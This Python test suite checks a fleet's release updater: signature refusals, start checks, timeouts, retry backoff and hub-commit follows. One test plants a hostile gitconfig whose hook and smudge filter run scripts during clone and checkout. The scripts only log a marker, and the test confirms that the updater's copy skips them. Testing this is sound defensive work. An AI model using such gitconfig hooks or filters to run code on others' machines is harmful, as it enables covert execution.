        """The machine says it as a fact too, beside its floor (part 2): the release, the one it keeps, and why. On a
        Mac the server service runs as the same user, with the same floor: its own check of the release, which starts
        as a server, leaves its own record and writes nothing over the helper's."""
        service = self.fleet.machine("service")         # the server service's own checkout, at release 3
        four = self.fleet.release(4, files=NO_START)
        said = self.take(four)
        self.assertIsInstance(said, lifecycle.Refused)
        self.assertEqual(said, "Release 2026.11.4 did not start on this server, so the server keeps the version that "
                               "it runs: start-check: broken does not load: RuntimeError: no such setting here")
        self.assertEqual(self.head(), self.three)
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (self.released(self.three), None))
        git("fetch", "-q", "origin", cwd=service)
        self.assertIsNone(lifecycle.take(str(service), four, self.commands, str(self.floor), starts="server"))
        self.assertEqual(self.record("server"), {"result": "passed", "release": "2026.11.4",
                                                 "revision": self.released(four), "keeps": "2026.11.3", "reason": None})
        self.assertEqual(self.record(), {"result": "refused", "release": "2026.11.4", "revision": self.released(four),
                                         "keeps": "2026.11.3",
                                         "reason": "start-check: broken does not load: RuntimeError: no such setting "
                                                   "here"})

    def test_a_release_that_starts_here_moves_as_before_after_one_check(self):
        four = self.fleet.release(4)
        self.assertIsNone(self.take(four))
        self.assertEqual((self.head(), len(self.copies()), len(self.checks())), (four, 1, 1))
        self.assertEqual(lifecycle.read_floor(str(self.floor)), (self.released(four), None))
        self.assertEqual(self.record(), {"result": "passed", "release": "2026.11.4", "revision": self.released(four),
                                         "keeps": "2026.11.3", "reason": None})

    def test_the_copy_runs_no_hook_and_no_filter_of_the_user_s_gitconfig(self):
        """Release's readers: the copy of the start check took the user's template (init.templateDir, whose
        info/attributes names a filter) and hooks (core.hooksPath), so its clone and its checkout ran a filter and a
        hook that a session of that user can write, before the release's own check. Now the copy takes no template and
        runs no hook. A plain clone with the same gitconfig runs both: the gitconfig does what it says."""
        root = Path(tempfile.mkdtemp(prefix="fleet-hostile-gitconfig-"))
        self.addCleanup(shutil.rmtree, root, True)
        ran, hooks, template = root / "ran.log", root / "hooks", root / "template"
        hooks.mkdir()
        (template / "info").mkdir(parents=True)
        (template / "info" / "attributes").write_text("* filter=mark\n")
        for program, end in ((root / "mark.sh", "exec cat\n"), (hooks / "post-checkout", "")):
            program.write_text(f'#!/bin/sh\necho "$1 $PWD" >> "{ran}"\n{end}')
            program.chmod(0o755)
        config = root / "gitconfig"
        config.write_text(f"[core]\n\thooksPath = {hooks}\n[init]\n\ttemplateDir = {template}\n"
                          f'[filter "mark"]\n\tsmudge = {root / "mark.sh"} smudge\n')
        four = self.fleet.release(4)
        with patch.dict(os.environ, {"GIT_CONFIG_GLOBAL": str(config), "GIT_CONFIG_NOSYSTEM": "1"}):
            self.assertIsNone(self.take(four))
            plain = root / "plain"
            subprocess.run(["git", "clone", "-q", "--shared", str(self.kit), str(plain)], capture_output=True,
                           timeout=120, stdin=subprocess.DEVNULL, check=True)
        self.assertEqual((self.head(), len(self.copies()), len(self.checks())), (four, 1, 1))
        lines = ran.read_text().splitlines()
        here = os.path.realpath(plain)
        self.assertTrue({"smudge", "0" * 40}.issubset({one.split(" ", 1)[0] for one in lines
                                                       if os.path.realpath(one.split(" ", 1)[1]) == here}), lines)
        self.assertEqual([one for one in lines if "fleet-start-check-" in one], [])

    def test_a_move_of_data_only_makes_no_copy(self):
        """Each task start syncs the checkout: a change of the owner's files alone pays for no clone."""
        data = self.data()
        self.assertIsNone(self.take(data))
        self.assertEqual((self.head(), self.copies(), self.checks()), (data, [], []))
        self.assertIsNone(self.record())            # no check was due, so no record says one

    def test_a_commit_that_may_take_refuses_is_never_copied_or_run(self):
        """No code of a tree runs before its signature passed."""
        forged = self.fleet.forged("fleet.py", STARTS + "VERSION = 'forged'\n")
        self.assertIn("is not release 2026.11.3: it differs in fleet.py", self.take(forged))
        self.assertEqual((self.head(), self.copies(), self.checks()), (self.three, [], []))

    def test_a_release_that_did_not_start_is_not_copied_again_and_another_release_is_checked(self):
        """The hub asks again at each change of the owner's files, which are later commits of the same release: they
        are refused with the same words and no new copy. A new release is checked, and moves when it starts."""
        refused = self.take(self.fleet.release(4, files=NO_START))
        place = Path(lifecycle.start_record_path(str(self.floor), "helper"))
        first = json.loads(place.read_text())
        place.write_text(json.dumps(dict(first, at=1.0)))      # as if that refusal was long ago
        self.assertEqual(self.take(self.data()), refused)
        self.assertEqual((self.head(), len(self.copies())), (self.three, 1))
        # served again from memory: the same record, as new as this refusal, so as new as the update that it stopped
        again = json.loads(place.read_text())
        self.assertEqual(dict(again, at=None), dict(first, at=None))
        self.assertGreaterEqual(again["at"], first["at"])
        five = self.fleet.release(5, files={"fleet.py": STARTS})
        self.assertIsNone(self.take(five))
        self.assertEqual((self.head(), len(self.copies())), (five, 2))
        self.assertEqual((self.record()["result"], self.record()["release"]), ("passed", "2026.11.5"))

    def test_a_check_that_cannot_run_moves_as_before_says_so_and_keeps_nothing(self):
        """A full disk is a fault of the checker, not of the release that may_take let through: the move goes on as it
        did before this check, a line on standard error says so, and a later release that does not start is still
        refused."""
        four = self.fleet.release(4, files=NO_START)

        def full(argv, timeout=20, cwd=None):
            if argv[:2] == ["git", "clone"]:
                return 128, "", "fatal: could not create work tree dir: No space left on device"
            return self.commands(argv, timeout, cwd)
        with contextlib.redirect_stderr(io.StringIO()) as said:
            self.assertIsNone(self.take(four, run=full))
        self.assertEqual(self.head(), four)
        self.assertEqual(said.getvalue(), "Release 2026.11.4 is taken without its start check, which could not run on "
                                          "this server: fatal: could not create work tree dir: No space left on "
                                          "device\n")
        self.assertEqual(self.record(), {"result": "not_run", "release": "2026.11.4", "revision": self.released(four),
                                         "keeps": "2026.11.3",
                                         "reason": "fatal: could not create work tree dir: No space left on device"})
        self.assertIsInstance(self.take(self.fleet.release(5)), lifecycle.Refused)
        self.assertEqual(self.head(), four)

    def test_no_temporary_folder_moves_as_before_and_raises_nothing(self):
        """A machine with no room for a temporary folder: the server's service and a task's start, which catch
        nothing, go on, and so does the move."""
        four = self.fleet.release(4)
        with patch.object(lifecycle.tempfile, "mkdtemp", side_effect=OSError(28, "No space left on device")), \
                contextlib.redirect_stderr(io.StringIO()) as said:
            self.assertIsNone(self.take(four))
        self.assertEqual(self.head(), four)
        self.assertEqual(said.getvalue(), "Release 2026.11.4 is taken without its start check, which could not run on "
                                          "this server: OSError: [Errno 28] No space left on device\n")

    def test_a_check_that_gave_no_answer_of_its_own_moves_as_before_and_keeps_nothing(self):
        """Only the release's own answer refuses: its command ended by itself with a status above 0. A command that
        could not start (no memory for one more process) or that a signal ended (the kernel's out-of-memory killer)
        gave none: the move goes on as it did before this check, one line on standard error says why, the record says
        not_run, and nothing is kept, so a later commit of that release would be checked again."""
        machines = {case: self.fleet.machine(case) for case in ("spawn", "signal")}       # each at release 3
        four = self.fleet.release(4, files=STOPS)
        git("fetch", "-q", "origin", cwd=self.kit)
        real = subprocess.run

        def no_memory(argv, **kwargs):
            if "start-check" in argv:
                raise OSError(12, "Cannot allocate memory")
            return real(argv, **kwargs)
        for case, why in (("spawn", "its start check could not start: OSError: [Errno 12] Cannot allocate memory"),
                          ("signal", "its start check was ended by signal 9")):
            kit = machines[case]
            git("fetch", "-q", "origin", cwd=kit)
            with patch.dict(os.environ, START_CASE=case), patch.object(lifecycle, "START_CHECK_WAIT", 3), \
                    patch.object(lifecycle.subprocess, "run", no_memory if case == "spawn" else real), \
                    contextlib.redirect_stderr(io.StringIO()) as said:
                self.assertIsNone(lifecycle.take(str(kit), four, self.commands, str(self.floor), starts="helper"), case)
            self.assertEqual(self.head(kit), four, case)
            self.assertEqual(said.getvalue(), "Release 2026.11.4 is taken without its start check, which could not run "
                                              f"on this server: {why}\n", case)
            self.assertEqual(self.record(), {"result": "not_run", "release": "2026.11.4", "keeps": "2026.11.3",
                                             "revision": self.released(four), "reason": why}, case)
            self.assertNotIn(os.path.realpath(kit), lifecycle._REFUSED, case)
        self.assertEqual(len(self.checks()), 2)

    def test_a_check_that_did_not_end_in_time_keeps_the_checkout_and_is_checked_again_once(self):
        """A release that hangs as it loads would hang the program that starts it, the dead machine that this check
        prevents, and a loaded server can be why too: a check whose wait ran out keeps the checkout and the floor, its
        record says timed_out, and its words are no refusal (the helper's update fails in them, and Update can try
        again). The next request of the same release checks it again; a second time-out in this process is kept, with
        words that say so (the first words, "checked again at the next update", would be false from then on), and
        each later target of that release gets those words and its record again, with no copy and no wait: each task
        start of each agent of the server would else wait for it. Another release is checked."""
        four = self.fleet.release(4, files=STOPS)
        words = ("Release 2026.11.4 was not taken this time: its start check did not end within 3 seconds. It is "
                 "checked again at the next update.")
        kept = ("Release 2026.11.4 was not taken: its start check did not end within 3 seconds two times. It is "
                "checked again with the next release, or when this program starts again.")
        place = Path(lifecycle.start_record_path(str(self.floor), "helper"))
        with patch.dict(os.environ, START_CASE="wait"), patch.object(lifecycle, "START_CHECK_WAIT", 3):
            said = self.take(four)
            self.assertEqual((type(said), said), (lifecycle.CheckTimedOut, words))
            self.assertEqual((self.head(), lifecycle.read_floor(str(self.floor))),
                             (self.three, (self.released(self.three), None)))
            self.assertEqual(self.record(), {"result": "timed_out", "release": "2026.11.4", "keeps": "2026.11.3",
                                             "revision": self.released(four),
                                             "reason": "its start check did not end within 3 seconds"})
            self.assertEqual((self.take(four), len(self.checks())), (kept, 2))      # checked again, once
            place.write_text(json.dumps(dict(json.loads(place.read_text()), at=1.0)))
            said = self.take(self.data())               # a later commit of the same release
            self.assertEqual((type(said), said, len(self.copies()), len(self.checks())),
                             (lifecycle.CheckTimedOut, kept, 2, 2))
            self.assertGreater(json.loads(place.read_text())["at"], 1.0)        # its record again, as new
        five = self.fleet.release(5, files=STOPS)       # START_CASE is gone: the release loads at once
        self.assertIsNone(self.take(five))
        self.assertEqual((self.head(), len(self.checks())), (five, 3))

    def test_a_record_that_cannot_be_written_changes_no_move_and_raises_nothing(self):
        """The record is a report, never a gate: where it cannot be written (here a folder stands in its place), a
        release that does not start is refused with the same words, one that starts moves, nothing raises, and no
        temporary file stays beside the floor."""
        place = Path(lifecycle.start_record_path(str(self.floor), "helper"))
        place.mkdir()
        said = self.take(self.fleet.release(4, files=NO_START))
        self.assertEqual((type(said), said[:40]), (lifecycle.Refused, "Release 2026.11.4 did not start on this "))
        self.assertEqual(self.head(), self.three)
        five = self.fleet.release(5, files={"fleet.py": STARTS})
        self.assertIsNone(self.take(five))
        self.assertEqual(self.head(), five)
        self.assertTrue(place.is_dir())
        self.assertEqual(sorted(p.name for p in place.parent.iterdir() if p.name.startswith(place.name)), [place.name])

    def test_a_mover_with_no_role_makes_no_copy_and_runs_no_check(self):
        """The hub's own update (it has its larger check), the installers and the owner's MCP server move as before."""
        four = self.fleet.release(4, files=NO_START)
        self.assertIsNone(self.take(four, starts=None))
        self.assertEqual((self.head(), self.copies(), self.checks()), (four, [], []))


class StartCheckCommand(unittest.TestCase):
    """`lifecycle.py start-check helper` in a tree of its own, run as a machine runs it: by its path, with -B."""

    def setUp(self):
        self.tree = Path(tempfile.mkdtemp(prefix="fleet-start-tree-"))
        self.addCleanup(shutil.rmtree, str(self.tree), True)
        for name in ("lifecycle.py", "onboard.py", "remote_mcp.py"):
            shutil.copy(KIT / name, self.tree / name)

    def check(self, files):
        for name, text in files.items():
            (self.tree / name).write_text(text)
        done = subprocess.run([sys.executable, "-B", str(self.tree / "lifecycle.py"), "start-check", "helper"],
                              cwd=self.tree, capture_output=True, text=True, timeout=120)
        return done.returncode, done.stdout.strip()

    def test_it_names_the_module_that_does_not_load_finds_one_that_a_function_imports_and_never_loads_hub(self):
        program = STARTS + "import early\n\n\ndef later():\n    import late\n    import hub\n"
        self.assertEqual(self.check({"fleet.py": program, "early.py": "", "late.py": "",
                                     "hub.py": "raise RuntimeError('the hub was loaded')\n"}),
                         (0, "start-check: this release starts here as helper"))
        code, line = self.check({"late.py": "def later(:\n"})
        self.assertEqual(code, 1)
        self.assertTrue(line.startswith("start-check: late does not load: SyntaxError: "), line)
        self.assertEqual(self.check({"late.py": "", "early.py": "raise ValueError('no such setting here')\n"}),
                         (1, "start-check: early does not load: ValueError: no such setting here"))
        self.assertEqual(list(self.tree.rglob("*.pyc")), [])

    def test_each_file_that_the_helper_starts_by_its_path_compiles_and_none_runs(self):
        """The import step never reads a hook or a runner that a program starts by its path: a line that the machine's
        Python refuses in hook_hosts.py passed the check on Ubuntu 22.04, and then each tool call of each session there
        ended with status 2. Each such file compiles with the machine's Python, and so does each file that it imports
        (hook_clean.py's hidden.py), and none of them runs: a hook that ran here would read and write the machine."""
        ran = "raise SystemExit('it ran')\n"
        self.assertEqual(self.check({"fleet.py": STARTS, "hook_hosts.py": ran, "hook_clean.py": "import hidden\n",
                                     "hidden.py": ran}),
                         (0, "start-check: this release starts here as helper"))
        code, line = self.check({"hook_hosts.py": "def hosts(:\n"})
        self.assertEqual(code, 1)
        self.assertTrue(line.startswith("start-check: hook_hosts.py does not compile: SyntaxError: "), line)
        code, line = self.check({"hook_hosts.py": ran, "hidden.py": "def clean(:\n"})
        self.assertEqual(code, 1)
        self.assertTrue(line.startswith("start-check: hidden.py does not compile: SyntaxError: "), line)

    def test_every_file_that_a_program_starts_by_its_path_is_in_its_role_s_list(self):
        """A new hook or runner that fleet.py or server.py starts by its path and that START_FILES does not name is a
        file that no check compiles. Each .py file of this tree that the program names in a path (os.path.join(<a
        folder>, "<file>.py")) or in a command line ([sys.executable, "<file>.py", ...]) is the program itself, in its
        role's START_FILES, or in START_NOT_STARTED with why; each listed file is in the tree, and none is in both."""
        import ast
        for role, program in lifecycle.START_PROGRAMS.items():
            found = set()
            for node in ast.walk(ast.parse((KIT / program).read_text(encoding="utf-8"))):
                if isinstance(node, ast.Call) and ast.unparse(node.func) == "os.path.join":
                    named = node.args
                elif isinstance(node, (ast.List, ast.Tuple)) and node.elts and \
                        ast.unparse(node.elts[0]) == "sys.executable":
                    named = node.elts
                else:
                    continue
                found |= {one.value for one in named if isinstance(one, ast.Constant) and isinstance(one.value, str)
                          and one.value.endswith(".py") and (KIT / one.value).is_file()}
            self.assertIn({"helper": "hook_hosts.py", "server": "home_reading.py"}[role], found)    # it sees them
            self.assertEqual(found - {program} - set(lifecycle.START_FILES[role]) - set(lifecycle.START_NOT_STARTED),
                             set(), role)
            self.assertEqual([name for name in lifecycle.START_FILES[role] if not (KIT / name).is_file()], [], role)
        self.assertEqual(set(lifecycle.START_NOT_STARTED) & {one for names in lifecycle.START_FILES.values()
                                                             for one in names}, set())

    def test_the_readings_run_their_code_and_no_package_scan(self):
        """`apt-get -s upgrade` can take a minute, and each agent of a server checks a release in the same seconds:
        the check proves that the code of the readings runs, not what the package lists say. Each reading runs its
        commands, the scan answers as a command that failed, and Lifecycle.security still runs it for its other
        callers (a helper's report and a service's reading)."""
        asked = []

        def run(argv, timeout=20, cwd=None):
            asked.append(list(argv))
            return 1, "", ""
        with patch.object(lifecycle, "_run", run):
            for role in lifecycle.START_PROGRAMS:
                lifecycle.start_readings(role, str(self.tree), "linux")
        self.assertIn("systemctl", [argv[0] for argv in asked])         # the security facts ran their code
        self.assertEqual([argv for argv in asked if argv[0] == "apt-get"], [])
        asked.clear()
        lifecycle.Lifecycle(str(self.tree), "vps", {}, None, lambda: False, run=run, platform_name="linux").security()
        self.assertIn("apt-get", [argv[0] for argv in asked])


# ---------------------------------------------------------------- every mover

class Mover(Repositories):
    """The task's line, for one mover: a forged commit and an old signed release move no checkout, and a real
    release does. A class of a mover says how that mover moves the checkout (`move`)."""

    def moved(self):
        return self.head()

    def test_a_forged_commit_moves_no_checkout(self):
        self.move(self.fleet.forged())
        self.assertEqual(self.moved(), self.three)

    def test_an_old_signed_release_moves_no_checkout(self):
        self.move(self.fleet.again(self.two))
        self.assertEqual(self.moved(), self.three)

    def test_a_real_release_moves_the_checkout(self):
        four = self.fleet.release(4)
        self.move(four)
        self.assertEqual(self.moved(), four)


class HelperUpdate(Mover):
    """fleet.py's helper takes the hub's revision when it is idle (Lifecycle.apply)."""
    def move(self, target):
        life = lifecycle.Lifecycle(str(self.kit), "vps", {"role": "worker", "runtime": "codex"}, None, lambda: False,
                                   restart=lambda: True, run=machine_run, home=str(self.home), floor=str(self.floor))
        life.report = lambda *a, **k: None
        self.restarted, self.life = life.apply(target), life

    def test_a_refused_move_is_a_failed_update_and_no_restart(self):
        self.move(self.fleet.forged())
        self.assertFalse(self.restarted)

    def test_a_release_that_does_not_start_here_is_a_failed_update_in_its_own_words_and_no_restart(self):
        four = self.fleet.release(4, files=NO_START)
        self.move(four)
        self.assertEqual((self.restarted, self.life.state, self.head()), (False, "failed", self.three))
        self.assertEqual(self.life.detail, "Release 2026.11.4 did not start on this server, so the server keeps the "
                                           "version that it runs: start-check: broken does not load: RuntimeError: no "
                                           "such setting here")
        # beside the helper's floor, where each report of its next process reads it too (Lifecycle.collect)
        said = lifecycle.read_start_check(str(self.floor), "helper")
        self.assertEqual((said["result"], said["release"], said["keeps"], said["revision"]),
                         ("refused", "2026.11.4", "2026.11.3",
                          json.loads(git("show", f"{four}:{lifecycle.RELEASE_FILE}", cwd=self.kit))["revision"]))


    def test_a_check_that_did_not_end_in_time_is_a_failed_update_in_its_own_words_and_no_restart(self):
        four = self.fleet.release(4, files=STOPS)
        with patch.dict(os.environ, START_CASE="wait"), patch.object(lifecycle, "START_CHECK_WAIT", 3):
            self.move(four)
        self.assertEqual((self.restarted, self.life.state, self.head()), (False, "failed", self.three))
        self.assertEqual(self.life.detail, "Release 2026.11.4 was not taken this time: its start check did not end "
                                           "within 3 seconds. It is checked again at the next update.")


class TaskStartSync(Mover):
    """The helper brings the checkout up to date before a task session (lifecycle.follow_config_ref, as
    fleet.Helper.sync_checkout calls it)."""
    def move(self, target):
        self.said = lifecycle.follow_config_ref(str(self.kit), floor=str(self.floor), starts="helper", restore=True)


class ServerUpdate(Mover):
    """The server service takes the hub's revision when it has no job (server.Service.update)."""
    exact = False           # the status answer named the hub's own commit too (ServerUpdateExact)

    def move(self, target):
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(self.kit),
                                 home=str(self.home), floor=str(self.floor))
        if self.exact:
            service.config_head, service.code = target, [self.fleet.origin]
        self.restarts, self.service, said = [], service, io.StringIO()
        service.restart = lambda: self.restarts.append(target)
        self.reports = []                                   # what each report out of the loop's turn said
        service.report = lambda homes=True: self.reports.append(service.reading().get("updating"))
        service.desired = target
        with contextlib.redirect_stderr(said):
            service.update()
        self.said = said.getvalue()

    def test_a_release_that_does_not_start_here_starts_nothing_and_gets_no_second_try(self):
        four = self.fleet.release(4, files={"server.py": NO_START["fleet.py"], "broken.py": NO_START["broken.py"]})
        self.move(four)
        self.assertEqual((self.restarts, self.service.loaded, self.service.stuck, self.head()),
                         ([], self.three, four, self.three))
        # with no commit of the hub's in the status answer, the follow of the tip says so first (design P3)
        self.assertEqual(self.said, ("" if self.exact else "checkout: the hub named no commit of its own, so the "
                                     "checkout follows the tip of config, as before\n") +
                         "Release 2026.11.4 did not start on this server, so the server keeps the version that it "
                         "runs: start-check: broken does not load: RuntimeError: no such setting here\n")
        # the hub heard of the move before the check, and of its end at once, not at the next round
        self.assertEqual(self.reports, [four, None])
        # beside the service's floor, which its next reading carries (server.Service.reading)
        self.assertEqual({k: v for k, v in lifecycle.read_start_check(str(self.floor), "server").items()
                          if k in ("result", "release", "keeps")},
                         {"result": "refused", "release": "2026.11.4", "keeps": "2026.11.3"})

    # ---- a passing failure (owner direction of 20 Dec: heal what heals): no stuck revision, a growing wait
    def timed_service(self, now, target):
        """A service on this checkout whose clock is now[0], with the hub's revision (and commit) `target`."""
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(self.kit),
                                 home=str(self.home), floor=str(self.floor), clock=lambda: now[0])
        if self.exact:
            service.config_head, service.code = target, [self.fleet.origin]
        service.restart, service.report = (lambda: None), (lambda homes=True: None)
        service.desired = target
        return service

    def test_a_start_check_that_did_not_end_in_time_is_tried_again_after_a_wait_and_marks_nothing_stuck(self):
        """A loaded server can make a good release's start check run out of time. Bug: update marked the revision
        stuck, so this server never took that release until the hub's next one."""
        four = self.fleet.release(4, files={"server.py": STOPS["fleet.py"], "stops.py": STOPS["stops.py"]})
        now = [1000.0]
        service = self.timed_service(now, four)
        with patch.dict(os.environ, START_CASE="wait"), patch.object(lifecycle, "START_CHECK_WAIT", 3), \
                contextlib.redirect_stderr(io.StringIO()):
            service.update()
        self.assertEqual((self.head(), service.loaded, service.stuck), (self.three, self.three, None))
        with contextlib.redirect_stderr(io.StringIO()):
            now[0] += server.UPDATE_RETRY_FIRST - 1
            service.update()                                # its wait is not over: no try
            self.assertEqual((self.head(), service.loaded), (self.three, self.three))
            now[0] += 1
            service.update()                                # the check ends in time now: the release is taken
        self.assertEqual((self.head(), service.loaded, service.stuck, service.retry), (four, four, None, None))

    def test_a_failed_git_diff_is_tried_again_with_a_growing_capped_wait_and_marks_nothing_stuck(self):
        """A git diff that fails under load says nothing of the revision. Bug: update marked it stuck for good."""
        four = self.fleet.release(4)
        now = [0.0]
        service = self.timed_service(now, four)
        real, tries = service.run, []

        def run(argv, *args, **kwargs):
            if argv[3:4] == ["diff"] and len(tries) < 8:
                tries.append(now[0])
                return 128, "", "fatal: cannot allocate memory"
            return real(argv, *args, **kwargs)
        service.run = run
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            while now[0] <= 6000:
                service.update()
                self.assertIsNone(service.stuck)
                now[0] += 10
        self.assertEqual(tries, [0, 60, 180, 420, 900, 1860, 3660, 5460])     # doubled each time, then the cap
        self.assertEqual((service.retry[:2], server.UPDATE_RETRY_CAP), ((four, 8), 1800))
        self.assertIn(f"checkout: git diff failed; this server tries {four[:12]} again in 1800 seconds", said.getvalue())
        self.assertEqual((self.head(), service.loaded), (self.three, self.three))
        five = self.fleet.release(5)                        # a new target tries at once, and git works again
        service.desired = five
        if self.exact:
            service.config_head = five
        with contextlib.redirect_stderr(io.StringIO()):
            service.update()
        self.assertEqual((self.head(), service.loaded, service.stuck, service.retry), (five, five, None, None))

    def test_a_refused_release_is_never_tried_again_however_long_it_waits(self):
        """The security line stays: a refusal (a release that does not start here) is stuck, with no retry."""
        four = self.fleet.release(4, files={"server.py": NO_START["fleet.py"], "broken.py": NO_START["broken.py"]})
        now = [0.0]
        service = self.timed_service(now, four)
        with contextlib.redirect_stderr(io.StringIO()):
            service.update()
            self.assertEqual((service.stuck, service.retry), (four, None))
            fetched = []
            service.run = lambda argv, *a, **k: fetched.append(argv) or (1, "", "")
            now[0] += 10 * server.UPDATE_RETRY_CAP
            service.update()
        self.assertEqual((fetched, self.head(), service.stuck), ([], self.three, four))

    def test_a_merge_that_does_not_fast_forward_stays_stuck_with_no_retry(self):
        """The line that stays: a checkout that cannot fast-forward to the revision gets no second try of it; only a
        passing git failure (lifecycle.GitFailed) waits and tries again."""
        if self.exact:
            self.skipTest("the follow of the hub's commit makes no merge")
        four = self.fleet.release(4)
        now = [0.0]
        service = self.timed_service(now, four)
        real = service.run
        service.run = lambda argv, *a, **k: (128, "", "fatal: Not possible to fast-forward, aborting.") \
            if "merge" in argv and "--ff-only" in argv else real(argv, *a, **k)
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            service.update()
        self.assertIn("git merge failed: fatal: Not possible to fast-forward", said.getvalue())    # not a refusal
        self.assertEqual((service.stuck, service.retry, self.head()), (four, None, self.three))


class ServerNewCheckout(Mover):
    """A new agent's checkout starts at the server's own checked revision (DevOps plan 0.2) and then follows the ref
    under the check (server.Service.checkout_step)."""
    exact = False           # the status answer named the hub's own commit too (ServerNewCheckoutExact)

    def move(self, target):
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(self.kit),
                                 home=str(self.home), floor=str(self.floor))
        service.post = lambda *a, **k: None
        if self.exact:
            service.config_head, service.code = target, [self.fleet.origin]
        try:
            service.checkout_step({"id": 1}, "vps")
        except server.StepFailed:
            pass                        # a refused move fails the step, and the checkout stays where it started

    def moved(self):
        return self.head(self.home / "fleet-vps")


class TaskStartExact(Mover):
    """The task-start sync when the task event names the hub's own commit (lifecycle.follow_hub_commit, design P3):
    the move goes onto exactly that commit, from the helper's own repository, under the same check."""
    def move(self, target):
        self.said = lifecycle.follow_config_ref(str(self.kit), floor=str(self.floor), starts="helper", head=target,
                                                code=[self.fleet.origin], place=str(self.home / "follow"))


class ServerUpdateExact(ServerUpdate):
    """The server service's update when its status answer named the hub's own commit (design P3)."""
    exact = True

    def made_service(self):
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(self.kit),
                                 home=str(self.home), floor=str(self.floor))
        service.code = [self.fleet.origin]
        return service

    def test_a_failed_hub_fetch_while_the_hub_answers_is_tried_again_and_marks_nothing_stuck(self):
        """The hub answers but the fetch of its commit fails (a dropped connection under load): nothing is known of
        the commit. Bug: update marked it stuck, so this server never took the hub's release."""
        four = self.fleet.release(4)
        now, fetched, said = [0.0], [], io.StringIO()
        service = self.timed_service(now, four)

        def dropped(folder, url, run=None):
            fetched.append(url)
            return 128, "", "fatal: the remote end hung up unexpectedly"
        with patch.object(lifecycle, "fetch_config", dropped), patch.object(lifecycle, "hub_answers",
                                                                             return_value=True), \
                contextlib.redirect_stderr(said):
            service.update()
        self.assertTrue(fetched)
        self.assertEqual((self.head(), service.loaded, service.stuck, service.retry[:2]),
                         (self.three, self.three, None, (four, 1)))
        self.assertIn(f"this server tries {four[:12]} again in {server.UPDATE_RETRY_FIRST} seconds", said.getvalue())
        now[0] += server.UPDATE_RETRY_FIRST                 # its wait is over, and the fetch works again
        with contextlib.redirect_stderr(io.StringIO()):
            service.update()
        self.assertEqual((self.head(), service.loaded, service.stuck, service.retry), (four, four, None, None))

    def test_a_failed_hub_config_fetch_is_tried_again_after_a_wait_and_marks_nothing_stuck(self):
        """The hub answers, but its config fetch fails (a killed fetch's lock, a dropped connection, load): a passing
        failure of git, which says nothing of the commit. Bug: update marked the hub's commit stuck, so this server
        never followed it until the hub named another one."""
        four = self.fleet.release(4)
        now = [0.0]
        service = self.timed_service(now, four)
        real, fetches = service.run, []

        def run(argv, *args, **kwargs):
            if "fetch" in argv and lifecycle.CONFIG_REFSPEC in argv and now[0] < server.UPDATE_RETRY_FIRST:
                fetches.append(now[0])
                return 128, "", "fatal: unable to access the hub: Connection reset by peer"
            return real(argv, *args, **kwargs)
        service.run = run
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            service.update()
            self.assertEqual((type(service.retry and service.retry[2]), service.stuck), (float, None), said.getvalue())
            now[0] = server.UPDATE_RETRY_FIRST - 1
            service.update()                                # its wait is not over: no try
        self.assertTrue(fetches, said.getvalue())
        self.assertEqual({at for at in fetches}, {0.0})
        self.assertIn(f"this server tries {four[:12]} again in {server.UPDATE_RETRY_FIRST} seconds", said.getvalue())
        self.assertEqual((self.head(), service.loaded), (self.three, self.three))
        now[0] = server.UPDATE_RETRY_FIRST
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            service.update()                                # the fetch works again: the hub's commit is taken
        self.assertEqual((self.head(), service.loaded, service.stuck, service.retry), (four, four, None, None),
                         said.getvalue())

    def test_the_hub_s_revision_before_its_own_commit_is_taken_with_it_and_refuses_nothing(self):
        """The status answer's 30-second revision is an owner's write, and the hub's own commit is a newer release
        after it. Bug: take() of that revision after the follow refuses it ("does not descend"), marks it stuck, can
        send a refusal, and the release is loaded a round late; or the code that the move loads is read against the
        older revision, so the service does not start again on the release's code."""
        data = self.fleet.commit(lambda work: (work / "profiles/vps.md").write_text(PROFILE + "\nNew words.\n"),
                                 "The owner's write")
        four = self.fleet.release(4)
        service, said, restarts = self.made_service(), io.StringIO(), []
        service.config_head, service.desired = four, data
        service.restart = lambda: restarts.append(service.updating)
        service.report = lambda homes=True: None
        with contextlib.redirect_stderr(said):
            service.update()
        self.assertEqual((self.head(), service.loaded, service.stuck, restarts), (four, four, None, [four]))
        self.assertEqual(said.getvalue(), "")
        with contextlib.redirect_stderr(said):
            service.update()                    # the next round: nothing to do
        self.assertEqual((said.getvalue(), restarts), ("", [four]))

    def test_the_status_answer_names_the_hub_s_commit_and_a_report_out_of_turn_keeps_the_loop_s(self):
        """server.Service.report reads config_head beside desired_revision, and only a commit id; report_now (a
        report out of the loop's turn) keeps the loop's own two. Bug: the follow never gets the hub's commit; a
        value of another shape becomes a follow's target; or a report out of turn moves the loop's next target."""
        service, answers = self.made_service(), []
        service.hub = type("Hub", (), {"call": lambda _self, method, path, body: (200, answers.pop(0))})()
        with patch.object(service, "reading", return_value={"security": {}}), \
                patch.object(service.life, "private_network", return_value=None), \
                patch.object(service, "adopt"), patch.object(service, "egress_round"):
            answers.append({"desired_revision": self.two, lifecycle.CONFIG_HEAD: self.three})
            service.report(homes=False)
            self.assertEqual((service.desired, service.config_head), (self.two, self.three))
            answers.append({"desired_revision": self.three, lifecycle.CONFIG_HEAD: self.two})
            service.report_now()
            self.assertEqual((service.desired, service.config_head), (self.two, self.three))
            answers.append({"desired_revision": self.three, lifecycle.CONFIG_HEAD: "HEAD"})
            service.report(homes=False)
            self.assertEqual((service.desired, service.config_head), (self.three, None))


    def test_a_hub_whose_port_does_not_answer_keeps_the_target_s_try_for_the_next_round(self):
        """The hub's port does not answer while the hub starts again after a release. Bug: the follow's failed fetch
        marks the hub's commit stuck, so the release gets no second try until the hub's next commit."""
        four = self.fleet.release(4)
        service, said = self.made_service(), io.StringIO()
        service.config_head, service.desired, service.code = four, four, [str(self.tmp / "gone.git")]
        service.restart, service.report = (lambda: None), (lambda homes=True: None)
        with contextlib.redirect_stderr(said):
            service.update()
        self.assertEqual((self.head(), service.stuck), (self.three, None))
        self.assertIn(f"this server tries {four[:12]} again at the next round", said.getvalue())
